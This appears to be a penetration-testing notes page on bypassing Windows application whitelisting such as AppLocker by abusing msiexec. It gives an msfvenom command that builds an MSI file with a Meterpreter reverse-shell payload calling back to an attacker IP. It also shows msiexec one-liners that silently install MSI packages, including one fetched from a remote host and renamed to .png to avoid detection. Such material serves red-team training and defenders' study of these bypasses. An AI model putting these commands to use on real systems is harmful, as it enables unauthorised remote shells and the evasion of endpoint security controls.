# Application Whitelisting Bypasses
The purpose of this page is to contain all the technical details regarding bypassing application whitelisting solutions such as software restriction policies, applocker and device guard.
## MSIEXEC
MSIEXEC is a Microsoft utility which can be used to install applications. If MSI files are not blocked by AppLocker then it can allow an attacker to bypass AppLocker executable rules. 

Metasploit MSFVenom can be used to generate MSI files that contain a Meterpreter payload:

`msfvenon -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.100.3 LPORT=4444 -f msi > pentestlab.msi`

![MSI - Meterpreter Payload](https://pentestlab.files.wordpress.com/2017/06/msi-meterpreter-payload.png)

Execution of the MSI file on the target system will return a Meterpreter session:

![MSIEXEC - Meterpreter](https://pentestlab.files.wordpress.com/2017/06/msiexec-meterpreter.png)

Msiexec utility has the ability to execute MSI files either locally or remotely. Additionally MSI files that have been renamed to PNG to avoid detection can be also executed normally and have the same results.

`msiexec /quiet /i cmd.msi`

`msiexec /q /i http://192.168.100.3/tmp/cmd.png`

![](https://pentestlab.files.wordpress.com/2017/06/msiexec-command-prompt.png)

If command prompt is locked then MSIEXEC can be executed from Windows Run:

![](https://pentestlab.files.wordpress.com/2017/06/msiexec-via-run.png)
